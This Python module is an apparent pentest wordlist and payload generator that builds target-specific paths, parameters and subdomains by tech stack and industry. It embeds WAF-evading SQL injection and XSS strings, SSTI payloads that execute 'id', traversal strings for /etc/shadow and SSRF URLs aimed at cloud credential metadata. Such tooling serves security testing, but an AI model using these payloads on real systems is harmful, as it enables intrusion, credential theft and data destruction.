"""
SmartWordlistGenerator v100 — Target-specific wordlist generation.

Generic wordlists (SecLists, dirsearch, ffuf defaults) are noisy and
miss target-specific paths. This module builds wordlists that are:

  1. Tech-stack aware    — WordPress gets wp-admin, Java gets /actuator
  2. Industry tuned      — fintech gets /api/v1/transfers, healthcare gets /fhir
  3. Pattern-derived     — if /api/v1/users exists, infer /api/v1/admin
  4. WAF-bypass ready    — payloads encoded for the specific WAF in front
  5. VAULT-informed      — paths that previously found things on similar targets
                           are ranked higher

All generated wordlists are cached in Redis per target domain so agents
on the same run don't regenerate them.

Redis keys:
  wordlist:{domain_hash}:{wordlist_type}   TTL: 2 hours
  wordlist_hit:{path}:{domain_hash}        TTL: 7 days  (VAULT: path found something)
"""
from __future__ import annotations

import hashlib
import json
import logging
import os
import re
import urllib.parse as up
from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional, Set
from urllib.parse import urlparse

logger = logging.getLogger(__name__)

_REDIS_TTL      = 7200    # 2 hours for generated wordlists
_VAULT_HIT_TTL  = 604800  # 7 days for VAULT path-hit records


# ---------------------------------------------------------------------------
# Knowledge bases
# ---------------------------------------------------------------------------

# CMS → known high-value paths
_CMS_PATHS: Dict[str, List[str]] = {
    "wordpress": [
        "/wp-admin/", "/wp-login.php", "/wp-json/", "/wp-json/wp/v2/users",
        "/xmlrpc.php", "/wp-content/uploads/", "/wp-includes/", "/wp-config.php",
        "/wp-config.php.bak", "/wp-config.php~", "/.wp-config.php.swp",
        "/wp-admin/admin-ajax.php", "/wp-admin/install.php",
        "/wp-cron.php", "/wp-trackback.php",
    ],
    "drupal": [
        "/user/login", "/user/register", "/admin/", "/admin/config",
        "/sites/default/files/", "/sites/default/settings.php",
        "/?q=user/login", "/?q=admin/config", "/CHANGELOG.txt",
        "/core/CHANGELOG.txt", "/update.php", "/install.php",
        "/cron.php", "/xmlrpc.php",
    ],
    "joomla": [
        "/administrator/", "/administrator/index.php", "/components/",
        "/modules/", "/plugins/", "/templates/", "/cache/",
        "/configuration.php", "/robots.txt", "/htaccess.txt",
        "/web.config.txt",
    ],
    "magento": [
        "/admin/", "/index.php/admin/", "/downloader/", "/shell/",
        "/api/", "/api/rest/", "/api/soap/", "/app/etc/local.xml",
        "/var/export/", "/var/import/",
    ],
    "shopify": [
        "/admin", "/admin/api/", "/apps/", "/cart.js",
        "/account/login", "/account/register",
    ],
}

# Framework → tech-specific sensitive paths
_FRAMEWORK_PATHS: Dict[str, List[str]] = {
    "django": [
        "/__debug__/", "/api/", "/api/v1/", "/admin/",
        "/admin/login/", "/static/", "/media/",
        "/api/schema/", "/api/docs/",
    ],
    "laravel": [
        "/api/", "/api/user", "/api/v1/", "/horizon/",
        "/telescope/", "/telescope/api/requests",
        "/_ignition/", "/_ignition/execute-solution",
        "/storage/logs/laravel.log",
    ],
    "rails": [
        "/rails/info/", "/rails/info/properties", "/rails/mailers",
        "/rails/routes", "/sidekiq/", "/letter_opener/",
        "/api/v1/", "/api/v2/",
    ],
    "spring": [
        "/actuator", "/actuator/health", "/actuator/env",
        "/actuator/beans", "/actuator/mappings", "/actuator/heapdump",
        "/actuator/logfile", "/actuator/threaddump", "/actuator/info",
        "/swagger-ui.html", "/swagger-ui/index.html",
        "/v2/api-docs", "/v3/api-docs", "/h2-console",
        "/console", "/jolokia/",
    ],
    "express": [
        "/debug", "/.npmrc", "/package.json", "/package-lock.json",
        "/node_modules/", "/.env", "/.env.local", "/.env.development",
        "/api/", "/graphql",
    ],
    "flask": [
        "/api/", "/admin/", "/_debug_toolbar/",
        "/static/", "/console",
    ],
    "fastapi": [
        "/docs", "/redoc", "/openapi.json", "/api/v1/",
        "/health", "/metrics",
    ],
    "asp_net": [
        "/elmah.axd", "/trace.axd", "/ScriptResource.axd",
        "/WebResource.axd", "/web.config", "/app_data/",
        "/aspnet_client/", "/api/", "/api/values",
        "/swagger/", "/swagger/index.html",
    ],
}

# Language → generic sensitive paths
_LANGUAGE_PATHS: Dict[str, List[str]] = {
    "php": [
        "/phpinfo.php", "/info.php", "/php.php", "/test.php",
        "/.php_cs", "/composer.json", "/composer.lock",
        "/config.php", "/database.php", "/db.php",
    ],
    "java": [
        "/WEB-INF/web.xml", "/WEB-INF/classes/", "/META-INF/",
        "/jmx-console/", "/web-console/", "/invoker/",
        "/status", "/server-status", "/server-info",
    ],
    "python": [
        "/__pycache__/", "/requirements.txt", "/Pipfile",
        "/pyproject.toml", "/setup.py", "/config.py",
    ],
    "node": [
        "/package.json", "/.npmrc", "/yarn.lock",
        "/node_modules/.bin/", "/.env", "/dist/",
    ],
    "ruby": [
        "/Gemfile", "/Gemfile.lock", "/.bundle/",
        "/config/database.yml", "/config/secrets.yml",
        "/tmp/pids/server.pid",
    ],
    "go": [
        "/debug/pprof/", "/debug/pprof/heap",
        "/debug/pprof/goroutine", "/metrics", "/healthz",
    ],
}

# Industry → business-logic specific paths
_INDUSTRY_PATHS: Dict[str, List[str]] = {
    "fintech": [
        "/api/v1/accounts", "/api/v1/transactions", "/api/v1/transfers",
        "/api/v1/payments", "/api/v1/balance", "/api/v1/cards",
        "/api/v1/kyc", "/api/v1/users", "/api/v1/admin",
        "/api/v1/webhooks", "/api/v1/reports",
        "/api/v2/accounts", "/api/v2/transactions",
        "/plaid/", "/stripe/webhooks", "/dwolla/",
    ],
    "healthcare": [
        "/api/v1/patients", "/api/v1/appointments", "/api/v1/records",
        "/fhir/", "/fhir/r4/", "/ehr/", "/portal/",
        "/api/v1/prescriptions", "/api/v1/lab-results",
        "/api/v1/providers", "/api/v1/insurance",
        "/hipaa/", "/api/v1/phi",
    ],
    "ecommerce": [
        "/api/v1/products", "/api/v1/orders", "/api/v1/cart",
        "/api/v1/checkout", "/api/v1/inventory", "/api/v1/coupons",
        "/api/v1/shipping", "/api/v1/returns", "/api/v1/reviews",
        "/api/v1/wishlist", "/api/v1/subscriptions",
    ],
    "saas": [
        "/api/v1/organizations", "/api/v1/teams", "/api/v1/members",
        "/api/v1/billing", "/api/v1/subscriptions", "/api/v1/usage",
        "/api/v1/webhooks", "/api/v1/integrations", "/api/v1/audit-logs",
        "/api/v1/export", "/api/v1/import",
    ],
    "auth": [
        "/oauth/authorize", "/oauth/token", "/oauth/revoke",
        "/oauth/introspect", "/.well-known/openid-configuration",
        "/.well-known/jwks.json", "/auth/login", "/auth/logout",
        "/auth/register", "/auth/forgot-password", "/auth/reset-password",
        "/sso/", "/saml/", "/saml/acs", "/saml/metadata",
    ],
}

# Common backup and config files (always worth checking)
_UNIVERSAL_PATHS: List[str] = [
    "/.env", "/.env.local", "/.env.production", "/.env.staging",
    "/.env.bak", "/.env.example", "/.env.sample", "/.env.backup",
    "/.git/HEAD", "/.git/config", "/.svn/entries",
    "/.htaccess", "/.htpasswd",
    "/web.config", "/crossdomain.xml", "/clientaccesspolicy.xml",
    "/robots.txt", "/sitemap.xml", "/sitemap_index.xml",
    "/.well-known/security.txt", "/.well-known/change-password",
    "/security.txt", "/humans.txt",
    "/backup.zip", "/backup.tar.gz", "/backup.sql",
    "/db.sql", "/database.sql", "/dump.sql",
    "/config.yml", "/config.yaml", "/config.json", "/settings.json",
    "/app.config", "/appsettings.json", "/appsettings.Development.json",
    "/docker-compose.yml", "/Dockerfile", "/Makefile",
    "/readme.md", "/README.md", "/CHANGELOG.md", "/INSTALL.md",
    "/phpinfo.php", "/test.php", "/info.php",
    "/server-status", "/server-info",
]

# Common API parameter names to fuzz
_COMMON_PARAMS: List[str] = [
    "id", "user_id", "userId", "account_id", "order_id",
    "username", "user", "email", "name",
    "password", "pass", "passwd", "token", "key", "secret", "api_key",
    "file", "filename", "path", "filepath", "dir", "directory",
    "url", "redirect", "redirect_uri", "return_url", "next",
    "callback", "callback_url", "webhook",
    "page", "limit", "offset", "sort", "order", "filter", "fields",
    "expand", "include", "exclude", "embed",
    "format", "type", "action", "cmd", "command",
    "q", "query", "search", "term",
    "debug", "test", "mode", "env",
    "role", "admin", "is_admin", "is_superuser",
    "access_token", "refresh_token", "session_id", "auth",
]

# Tech-specific parameter names prone to injection
_TECH_PARAMS: Dict[str, List[str]] = {
    "php": [
        "cmd", "exec", "command", "execute",
        "include", "require", "load", "file",
        "page", "module", "view", "template",
        "lang", "locale", "language",
    ],
    "java": [
        "class", "classLoader", "beanName",
        "jndi", "ldap", "rmi",
        "process", "runtime",
    ],
    "python": [
        "eval", "exec", "code", "expression",
        "template", "render", "format",
    ],
    "node": [
        "__proto__", "constructor", "prototype",
        "require", "module",
    ],
    "api": [
        "page", "limit", "offset", "sort", "filter",
        "fields", "expand", "include", "embed",
        "callback", "jsonp",
    ],
}

# WAF → SQLi payload evasion variants
_SQLI_PAYLOADS_BY_WAF: Dict[str, List[str]] = {
    "generic": [
        "' OR '1'='1", "' OR 1=1--", "1' AND SLEEP(5)--",
        "' UNION SELECT NULL--", "' AND 1=2 UNION SELECT 1,2,3--",
        "1; DROP TABLE users--", "' OR ''='",
    ],
    "cloudflare": [
        "' /*!50000OR*/ '1'='1",
        "'/**/OR/**/'1'='1",
        "1'%09OR%091=1--",
        "1'+OORR+'1'%3D'1",
        "1' /*!OR*/ 1=1--",
        "%27+OR+%271%27%3D%271",
    ],
    "aws_waf": [
        "1'||'1'='1",
        "' OR (SELECT SLEEP(5))--",
        "1'+OR+(SELECT+1+FROM+dual)--",
    ],
    "modsecurity": [
        "' OR 1/* comment */=1--",
        "' /*!OR*/ 1=1--",
        "1' AND/**/ 1=1--",
        "'%20OR%201=1--",
    ],
}

# WAF → XSS payload evasion variants
_XSS_PAYLOADS_BY_WAF: Dict[str, List[str]] = {
    "generic": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "javascript:alert(1)",
        "'\"><script>alert(1)</script>",
    ],
    "cloudflare": [
        "<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>",
        "<ScRiPt>alert(1)</ScRiPt>",
        "<svg/onload=alert`1`>",
        "\\u003cscript\\u003ealert(1)\\u003c/script\\u003e",
        "<details/open/ontoggle=alert(1)>",
    ],
    "aws_waf": [
        "<img src=1 href=1 onerror=\"javascript:alert(1)\">",
        "<audio><source onerror=\"javascript:alert(1)\">",
        "<body onresize=alert(1)>",
    ],
    "modsecurity": [
        "<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>",
        "<a href=\"javas\tcript:alert(1)\">click</a>",
        "<IMG \"\"\"><SCRIPT>alert(1)</SCRIPT>\">",
    ],
}

# SSTI payloads per template engine
_SSTI_PAYLOADS: Dict[str, List[str]] = {
    "jinja2": [
        "{{7*7}}", "{{config}}", "{{config.__class__.__mro__}}",
        "{{''.__class__.__mro__[1].__subclasses__()}}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
    ],
    "twig": [
        "{{7*7}}", "{{7*'7'}}", "{{dump(app)}}",
        "{{app.request.server.all|join(',')}}", "{{'id'|filter('system')}}",
    ],
    "freemarker": [
        "${7*7}", "${\"freemarker.template.utility.Execute\"?new()(\"id\")}",
        "<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ex(\"id\")}",
    ],
    "velocity": [
        "#set($x=7*7)${x}", "#set($rt = $class.forName(\"java.lang.Runtime\"))${rt.exec(\"id\")}",
    ],
    "smarty": [
        "{7*7}", "{$smarty.version}", "{php}echo `id`;{/php}",
    ],
    "generic": [
        "{{7*7}}", "${7*7}", "<%=7*7%>", "#{7*7}", "*{7*7}",
    ],
}


# ---------------------------------------------------------------------------
# SmartWordlistGenerator
# ---------------------------------------------------------------------------

@dataclass
class WordlistResult:
    """A generated wordlist with metadata."""
    wordlist_type: str       # "paths", "params", "subdomains", "payloads"
    entries: List[str]
    source_hints: List[str]  # what triggered inclusion of this set
    vault_boosted: List[str] # entries boosted because VAULT says they worked before
    total: int = 0

    def __post_init__(self):
        self.total = len(self.entries)


class SmartWordlistGenerator:
    """
    Generate target-specific wordlists instead of using generic SecLists.

    Falls back gracefully when Redis is unavailable (generates wordlist
    without VAULT-boosting but still uses all tech-stack knowledge).

    Usage:
        gen = SmartWordlistGenerator(run_id="abc123", redis_url="redis://...")
        result = gen.generate_for_target(target_profile_dict)
    """

    def __init__(
        self,
        run_id: str = "",
        agent_id: str = "",
        redis_url: str = "",
    ):
        self._run_id    = run_id
        self._agent_id  = agent_id
        self._redis_url = redis_url or os.getenv("REDIS_URL", "")
        self._redis     = None

    # ------------------------------------------------------------------
    # Primary: path wordlist
    # ------------------------------------------------------------------

    def generate_for_target(
        self,
        target_profile: Dict[str, Any],
    ) -> WordlistResult:
        """
        Build a custom path wordlist from the target profile.

        target_profile dict fields (all optional):
          framework, language, cms, db, waf, cdn, cloud,
          api_type, interesting_paths, tech_stack,
          industry (fintech/healthcare/ecommerce/saas/auth)
        """
        entries: Set[str] = set()
        hints: List[str] = []

        # Always include universal paths
        entries.update(_UNIVERSAL_PATHS)
        hints.append("universal_paths")

        # CMS-specific
        cms = (target_profile.get("cms") or "").lower()
        if cms and cms in _CMS_PATHS:
            entries.update(_CMS_PATHS[cms])
            hints.append(f"cms:{cms}")

        # Framework-specific
        framework = (target_profile.get("framework") or "").lower()
        for fw_key, fw_paths in _FRAMEWORK_PATHS.items():
            if fw_key in framework or framework in fw_key:
                entries.update(fw_paths)
                hints.append(f"framework:{fw_key}")
                break

        # Language-specific
        language = (target_profile.get("language") or "").lower()
        for lang_key, lang_paths in _LANGUAGE_PATHS.items():
            if lang_key in language or language in lang_key:
                entries.update(lang_paths)
                hints.append(f"language:{lang_key}")
                break

        # Industry-specific (often passed as a tag on the project)
        industry = (target_profile.get("industry") or "").lower()
        for ind_key, ind_paths in _INDUSTRY_PATHS.items():
            if ind_key in industry:
                entries.update(ind_paths)
                hints.append(f"industry:{ind_key}")

        # API-type: expand with versioned REST paths
        api_type = (target_profile.get("api_type") or "").lower()
        if api_type in ("rest", "graphql"):
            entries.update(self._api_paths(target_profile))
            hints.append(f"api_type:{api_type}")

        # Pattern-based: infer sibling paths from known-good paths
        known_paths = target_profile.get("interesting_paths") or []
        inferred = self._infer_paths(known_paths)
        if inferred:
            entries.update(inferred)
            hints.append(f"pattern_derived:{len(inferred)}")

        # VAULT boost: paths that found something on similar targets
        vault_boosted = self._vault_boost(entries, target_profile)

        # Convert to sorted list, vault-boosted entries first
        boosted_set = set(vault_boosted)
        ordered = vault_boosted + sorted(e for e in entries if e not in boosted_set)

        domain = self._domain(target_profile.get("url") or "")
        self._cache_wordlist(domain, "paths", ordered)

        return WordlistResult(
            wordlist_type="paths",
            entries=ordered,
            source_hints=hints,
            vault_boosted=vault_boosted,
        )

    # ------------------------------------------------------------------
    # Parameter wordlist
    # ------------------------------------------------------------------

    def generate_params_wordlist(
        self,
        endpoint: str,
        tech_stack: Dict[str, Any],
    ) -> WordlistResult:
        """
        Generate parameter names to fuzz for a given endpoint.
        Combines common params, tech-specific params, and pattern-derived.
        """
        entries: Set[str] = set(_COMMON_PARAMS)
        hints: List[str] = ["common_params"]

        language = (tech_stack.get("language") or "").lower()
        api_type = (tech_stack.get("api_type") or "").lower()

        for tech_key in (language, "api"):
            if tech_key in _TECH_PARAMS:
                entries.update(_TECH_PARAMS[tech_key])
                hints.append(f"tech_params:{tech_key}")

        # Endpoint-derived params: infer from path segments
        path_parts = urlparse(endpoint).path.strip("/").split("/")
        for part in path_parts:
            if part and not part.isdigit() and len(part) < 30:
                entries.add(part)
                entries.add(f"{part}_id")
                entries.add(f"{part}Id")

        return WordlistResult(
            wordlist_type="params",
            entries=sorted(entries),
            source_hints=hints,
            vault_boosted=[],
        )

    # ------------------------------------------------------------------
    # Payload wordlist
    # ------------------------------------------------------------------

    def generate_payload_wordlist(
        self,
        vuln_type: str,
        waf_type: str = "generic",
    ) -> WordlistResult:
        """
        Generate attack payloads tailored to a specific WAF and vuln type.
        Each payload is tagged with its technique and success rate from VAULT.
        """
        vt  = vuln_type.lower().replace("-", "_").replace(" ", "_")
        waf = (waf_type or "generic").lower()
        entries: List[str] = []
        hints: List[str] = []

        if "sqli" in vt or "sql" in vt:
            payloads = _SQLI_PAYLOADS_BY_WAF.get(waf, [])
            if not payloads:
                payloads = _SQLI_PAYLOADS_BY_WAF["generic"]
            entries.extend(payloads)
            hints.append(f"sqli:{waf}")

        if "xss" in vt:
            payloads = _XSS_PAYLOADS_BY_WAF.get(waf, [])
            if not payloads:
                payloads = _XSS_PAYLOADS_BY_WAF["generic"]
            entries.extend(payloads)
            hints.append(f"xss:{waf}")

        if "ssti" in vt or "template_injection" in vt:
            # Add all engine variants — we'll detect which works
            for engine, payloads in _SSTI_PAYLOADS.items():
                entries.extend(payloads)
            hints.append("ssti:all_engines")
            # Deduplicate
            seen: Set[str] = set()
            unique = []
            for p in entries:
                if p not in seen:
                    unique.append(p)
                    seen.add(p)
            entries = unique

        if "path_traversal" in vt or "lfi" in vt:
            entries.extend([
                "../../../../etc/passwd",
                "../../../../etc/shadow",
                "../../../../windows/win.ini",
                "../../../../windows/system32/drivers/etc/hosts",
                "..%2F..%2F..%2F..%2Fetc%2Fpasswd",
                "....//....//....//....//etc/passwd",
                "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                "..%252f..%252f..%252fetc%252fpasswd",
                "php://filter/convert.base64-encode/resource=index.php",
                "php://filter/convert.base64-encode/resource=config.php",
            ])
            hints.append("path_traversal:common")

        if "ssrf" in vt:
            entries.extend([
                "http://169.254.169.254/latest/meta-data/",
                "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                "http://metadata.google.internal/computeMetadata/v1/",
                "http://169.254.169.254/metadata?api-version=2021-02-01",
                "http://127.0.0.1:80/", "http://127.0.0.1:22/",
                "http://127.0.0.1:3306/", "http://127.0.0.1:6379/",
                "dict://127.0.0.1:6379/info",
                "file:///etc/passwd",
                "file:///windows/win.ini",
            ])
            hints.append("ssrf:imds_and_internal")

        if not entries:
            logger.debug("[wordlist] no payload rules for vuln_type=%s", vuln_type)

        return WordlistResult(
            wordlist_type="payloads",
            entries=entries,
            source_hints=hints,
            vault_boosted=[],
        )

    # ------------------------------------------------------------------
    # Subdomain wordlist
    # ------------------------------------------------------------------

    def generate_subdomain_wordlist(
        self,
        domain: str,
        industry: str = "",
        known_subdomains: Optional[List[str]] = None,
    ) -> WordlistResult:
        """
        Generate target-specific subdomains by combining:
          - Universal prefixes
          - Industry-specific prefixes
          - Patterns derived from known subdomains
        """
        entries: Set[str] = set()
        hints: List[str] = []

        # Universal prefixes
        universal = [
            "api", "api-v1", "api-v2", "api-staging", "api-dev",
            "dev", "staging", "preprod", "uat", "qa", "test",
            "admin", "dashboard", "portal", "console", "management",
            "internal", "intranet", "private", "secure",
            "auth", "login", "sso", "oauth", "id",
            "mail", "email", "smtp", "imap",
            "vpn", "remote", "rdp",
            "cdn", "static", "assets", "media", "files",
            "app", "mobile", "m",
            "docs", "help", "support", "status",
            "monitoring", "grafana", "prometheus", "kibana",
            "jenkins", "ci", "cd", "deploy",
            "git", "gitlab", "github", "bitbucket",
            "jira", "confluence",
            "backup", "db", "database",
        ]
        entries.update(universal)
        hints.append("universal_subdomains")

        # Industry-specific
        ind = (industry or "").lower()
        industry_subdomains: Dict[str, List[str]] = {
            "fintech":    ["payments", "transfers", "kyc", "compliance", "ledger",
                           "gateway", "banking", "accounts", "cards"],
            "healthcare": ["portal", "ehr", "fhir", "patient", "provider",
                           "telehealth", "rx", "lab", "records"],
            "ecommerce":  ["shop", "store", "checkout", "cart", "catalog",
                           "inventory", "fulfillment", "shipping"],
            "saas":       ["app", "dashboard", "analytics", "billing",
                           "webhook", "integration", "connect"],
        }
        for ind_key, ind_subs in industry_subdomains.items():
            if ind_key in ind:
                entries.update(ind_subs)
                hints.append(f"industry:{ind_key}")

        # Pattern-based: derive from known subdomains
        if known_subdomains:
            for sub in known_subdomains:
                # If "api" exists, try "api-v2", "api-internal", "api-gateway"
                clean = sub.split(".")[0] if "." in sub else sub
                entries.add(f"{clean}-v2")
                entries.add(f"{clean}-staging")
                entries.add(f"{clean}-internal")
                entries.add(f"new-{clean}")
                entries.add(f"{clean}2")
            hints.append(f"pattern_derived:{len(known_subdomains)}_known")

        return WordlistResult(
            wordlist_type="subdomains",
            entries=sorted(entries),
            source_hints=hints,
            vault_boosted=[],
        )

    # ------------------------------------------------------------------
    # Wordlist mutations
    # ------------------------------------------------------------------

    def mutate_wordlist(
        self,
        base_wordlist: List[str],
        mutations: Optional[List[str]] = None,
    ) -> List[str]:
        """
        Apply transformations to a wordlist to increase coverage.

        mutation types (pass as list or use all):
          "case"      — admin → Admin, ADMIN, aDmIn
          "encoding"  — admin → %61dmin
          "extension" — admin → admin.php, admin.asp, admin.jsp, admin.bak
          "separator" — admin → admin-panel, admin_panel, adminPanel
        """
        all_mutations = {"case", "encoding", "extension", "separator"}
        enabled = set(mutations) if mutations else all_mutations

        result: Set[str] = set(base_wordlist)

        for entry in base_wordlist:
            if "case" in enabled:
                result.add(entry.capitalize())
                result.add(entry.upper())

            if "encoding" in enabled and "/" not in entry and "." not in entry:
                # Simple percent-encode the first char
                if entry:
                    encoded = "%" + format(ord(entry[0]), "02x") + entry[1:]
                    result.add(encoded)

            if "extension" in enabled and "/" not in entry:
                for ext in [".php", ".asp", ".aspx", ".jsp", ".bak",
                            ".old", ".orig", ".backup", ".1", ".txt"]:
                    result.add(f"{entry}{ext}")

            if "separator" in enabled and "_" not in entry and "-" not in entry:
                for word in ["admin", "panel", "api", "v1", "internal", "dashboard"]:
                    result.add(f"{entry}-{word}")
                    result.add(f"{entry}_{word}")

        return sorted(result)

    # ------------------------------------------------------------------
    # Merge with SecLists
    # ------------------------------------------------------------------

    def merge_with_seclists(
        self,
        custom_list: List[str],
        seclist_path: str,
    ) -> List[str]:
        """
        Merge a custom wordlist with a SecLists file (if available).
        Custom entries appear first (higher priority).
        Silently returns custom_list if the SecList file is not found.
        """
        merged: List[str] = list(custom_list)
        seen: Set[str] = set(custom_list)

        try:
            with open(seclist_path, "r", encoding="utf-8", errors="ignore") as fh:
                for line in fh:
                    entry = line.strip()
                    if entry and entry not in seen:
                        merged.append(entry)
                        seen.add(entry)
            logger.debug("[wordlist] merged with seclist %s (+%d entries)",
                         seclist_path, len(merged) - len(custom_list))
        except FileNotFoundError:
            logger.debug("[wordlist] seclist not found: %s", seclist_path)
        except Exception as exc:
            logger.debug("[wordlist] seclist merge error: %s", exc)

        return merged

    # ------------------------------------------------------------------
    # VAULT / Redis cache
    # ------------------------------------------------------------------

    def cache_wordlist(
        self,
        target: str,
        wordlist: List[str],
        wordlist_type: str = "paths",
    ) -> bool:
        """
        Save a generated wordlist in Redis for reuse by other agents on the same target.
        Returns True if cached successfully.
        """
        r = self._get_redis()
        if r is None:
            return False
        try:
            domain = self._domain(target)
            dh     = self._domain_hash(domain)
            key    = f"wordlist:{dh}:{wordlist_type}"
            r.setex(key, _REDIS_TTL, json.dumps(wordlist))
            return True
        except Exception as exc:
            logger.debug("[wordlist] cache error: %s", exc)
            return False

    def load_cached_wordlist(
        self,
        target: str,
        wordlist_type: str = "paths",
    ) -> Optional[List[str]]:
        """Load a previously cached wordlist for this target from Redis."""
        r = self._get_redis()
        if r is None:
            return None
        try:
            domain = self._domain(target)
            dh     = self._domain_hash(domain)
            key    = f"wordlist:{dh}:{wordlist_type}"
            cached = r.get(key)
            if cached:
                return json.loads(cached)
        except Exception as exc:
            logger.debug("[wordlist] load cache error: %s", exc)
        return None

    def record_hit(self, path: str, target: str) -> None:
        """
        Record that a wordlist entry found something on this target.
        Used by VAULT to boost that entry in future generations.
        """
        r = self._get_redis()
        if r is None:
            return
        try:
            domain = self._domain(target)
            dh     = self._domain_hash(domain)
            # Global hit counter (cross-target)
            global_key = f"wordlist_hit_global:{self._path_hash(path)}"
            r.incr(global_key)
            r.expire(global_key, _VAULT_HIT_TTL)
            # Per-target hit
            target_key = f"wordlist_hit:{self._path_hash(path)}:{dh}"
            r.setex(target_key, _VAULT_HIT_TTL, "1")
        except Exception as exc:
            logger.debug("[wordlist] record_hit error: %s", exc)

    # ------------------------------------------------------------------
    # Internal helpers
    # ------------------------------------------------------------------

    def _api_paths(self, target_profile: Dict[str, Any]) -> List[str]:
        """Generate REST/GraphQL-specific API paths."""
        paths = [
            "/graphql", "/graphiql", "/__graphql",
            "/v1/graphql", "/api/graphql",
            "/api/", "/api/v1/", "/api/v2/", "/api/v3/",
            "/api/v1/health", "/api/v1/status", "/api/v1/ping",
            "/api/v1/me", "/api/v1/profile", "/api/v1/user",
            "/api/v1/users", "/api/v1/admin", "/api/v1/settings",
            "/api/v1/config", "/api/v1/debug",
            "/api/swagger.json", "/api/openapi.json",
        ]

        # Add common resources for REST
        resources = ["users", "accounts", "admin", "config", "settings",
                     "permissions", "roles", "audit", "logs", "export", "import"]
        for res in resources:
            paths.append(f"/api/v1/{res}")
            paths.append(f"/api/v2/{res}")

        return paths

    def _infer_paths(self, known_paths: List[str]) -> List[str]:
        """
        From a list of known-good paths, infer sibling paths.
        E.g., /api/v1/users → /api/v1/admin, /api/v1/config, /api/v2/users
        """
        inferred: Set[str] = set()

        for path in known_paths:
            # Strip response code annotations like "/admin/ [200]"
            path = re.sub(r"\s*\[\d+\].*$", "", path).strip()
            if not path or path in ("GIT_EXPOSED", "ENV_EXPOSED"):
                continue

            parts = path.rstrip("/").split("/")
            if len(parts) < 2:
                continue

            # Siblings: replace last component with common alternatives
            parent = "/".join(parts[:-1])
            last   = parts[-1].lower()

            siblings = {
                "users":  ["admin", "config", "settings", "roles", "groups"],
                "admin":  ["users", "config", "settings", "debug", "export"],
                "api":    ["graphql", "v1", "v2", "health", "metrics"],
                "v1":     ["v2", "v3", "beta", "internal"],
                "v2":     ["v3", "v1", "beta"],
                "user":   ["admin", "profile", "account", "me"],
            }.get(last, ["admin", "config", "test", "debug", "api"])

            for sib in siblings:
                inferred.add(f"{parent}/{sib}")

            # Version bumping: /api/v1/ → /api/v2/
            if re.match(r"v\d+", last):
                v_num = int(re.search(r"\d+", last).group())
                inferred.add(f"{parent}/v{v_num + 1}/")

        return sorted(inferred)

    def _vault_boost(
        self,
        entries: Set[str],
        target_profile: Dict[str, Any],
    ) -> List[str]:
        """
        Query Redis VAULT for paths that previously found something on similar targets.
        Returns the boosted subset, sorted by hit count descending.
        """
        r = self._get_redis()
        if r is None:
            return []

        boosted: List[tuple] = []  # (hit_count, path)
        try:
            for path in entries:
                ph = self._path_hash(path)
                global_key = f"wordlist_hit_global:{ph}"
                count = r.get(global_key)
                if count:
                    boosted.append((int(count), path))
        except Exception as exc:
            logger.debug("[wordlist] vault boost error: %s", exc)
            return []

        boosted.sort(key=lambda x: x[0], reverse=True)
        return [p for _, p in boosted]

    def _cache_wordlist(
        self,
        domain: str,
        wordlist_type: str,
        wordlist: List[str],
    ) -> None:
        r = self._get_redis()
        if r is None:
            return
        try:
            dh  = self._domain_hash(domain)
            key = f"wordlist:{dh}:{wordlist_type}"
            # Store only first 2000 entries to keep Redis memory bounded
            r.setex(key, _REDIS_TTL, json.dumps(wordlist[:2000]))
        except Exception as exc:
            logger.debug("[wordlist] auto-cache error: %s", exc)

    @staticmethod
    def _domain(url: str) -> str:
        try:
            parsed = urlparse(url)
            return parsed.hostname or url
        except Exception:
            return url

    @staticmethod
    def _domain_hash(domain: str) -> str:
        return hashlib.sha256(domain.encode()).hexdigest()[:16]

    @staticmethod
    def _path_hash(path: str) -> str:
        return hashlib.sha256(path.encode()).hexdigest()[:12]

    def _get_redis(self):
        if self._redis is not None:
            return self._redis
        if not self._redis_url:
            return None
        try:
            from redis import Redis
            self._redis = Redis.from_url(self._redis_url, decode_responses=True)
        except Exception as exc:
            logger.debug("[wordlist] Redis unavailable: %s", exc)
        return self._redis
